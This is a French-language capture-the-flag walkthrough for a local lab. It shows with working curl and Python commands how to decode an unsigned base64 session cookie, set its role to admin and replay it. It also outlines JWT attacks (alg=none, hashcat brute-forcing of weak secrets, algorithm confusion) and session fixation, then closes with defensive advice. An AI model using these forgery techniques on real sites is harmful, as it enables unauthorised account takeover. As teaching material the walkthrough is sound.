# Attaques de session / cookies

Challenge cible : **http://localhost:5008/** (cookie maison). Compte de test : `alice / alicepass123`.

## Comment ça marche

Après connexion, le serveur pose un cookie `token` qui est juste du JSON encodé en base64 (`{"user": "alice", "role": "user"}`), **sans aucune signature cryptographique**. Le serveur fait confiance à ce que le cookie dit, tel qu'il arrive. Si rien ne garantit son intégrité, le client (toi) peut le modifier.

## 1. Lire son propre cookie

Après connexion, regarde la valeur du cookie `token` (onglet "Application/Storage" du navigateur, ou) :

```bash
curl -s -c cookies.txt http://localhost:5008/ -d "username=alice" -d "password=alicepass123"
grep token cookies.txt
```

Décoder (c'est du base64url) :

```bash
TOKEN="<valeur_du_cookie>"
python3 -c "import base64,sys;print(base64.urlsafe_b64decode(sys.argv[1]))" "$TOKEN"
# -> b'{"user": "alice", "role": "user"}'
```

## 2. Modifier et réencoder — devenir admin

```bash
python3 -c "
import base64, json
payload = json.dumps({'user': 'alice', 'role': 'admin'}).encode()
print(base64.urlsafe_b64encode(payload).decode())
"
```

Réutiliser ce nouveau cookie :

```bash
curl -s -b "token=<NOUVEAU_TOKEN>" http://localhost:5008/admin
```

Le flag apparaît : le serveur n'a aucun moyen de savoir que tu as trafiqué le cookie, puisqu'il n'y a pas de signature à vérifier.

## 3. Pourquoi un vrai cookie de session doit être signé

Un cookie signé (ex: Flask `session` standard, JWT signé en HS256/RS256) ajoute une signature calculée avec une clé secrète connue seulement du serveur. Modifier le contenu change le contenu signé, donc la signature ne correspond plus → le serveur rejette. **Signer, ce n'est pas chiffrer** : les données restent lisibles (base64 n'est pas du chiffrement), seule la modification est détectée.

## 4. Attaques classiques sur de vrais tokens signés (connaissances générales, pas ce challenge)

```bash
# JWT avec alg=none : certaines libs mal configurées acceptent un JWT sans signature
# si on change l'en-tête alg en "none" et qu'on retire la signature.

# JWT avec clé faible : si le secret HS256 est devinable/faible, on peut forger
# n'importe quel token en bruteforçant le secret.
hashcat -m 16500 jwt.txt wordlist.txt

# Confusion d'algorithme RS256 -> HS256 : si le serveur accepte les deux et utilise
# la même clé pour vérifier, on peut parfois signer un faux token HS256 avec la
# clé PUBLIQUE RS256 (qui, elle, est connue de tous).

# Outils
jwt_tool.py <token> -T                 # explorer/modifier un JWT interactivement
```

## 5. Session fixation / prédiction d'id (autre famille, connaissances générales)

Si l'id de session est prévisible (compteur, hash d'infos connues comme l'email+date), on peut parfois **calculer** l'id de session d'un autre utilisateur plutôt que le voler. Ou si le serveur accepte un id de session fourni par l'attaquant avant la connexion (fixation), on peut piéger la victime pour qu'elle se connecte avec CET id, que l'attaquant connaît déjà.

## À retenir pour se défendre

- Toute donnée d'autorisation côté client doit être **signée** (JWT signé, `flask.session` avec `SECRET_KEY` fort) ou mieux, stockée côté serveur (session opaque + lookup en base/redis).
- Ne jamais faire confiance à un champ "role"/"admin" venant du client sans vérification serveur indépendante.
- Cookies `HttpOnly` + `Secure` + `SameSite=Strict/Lax`.
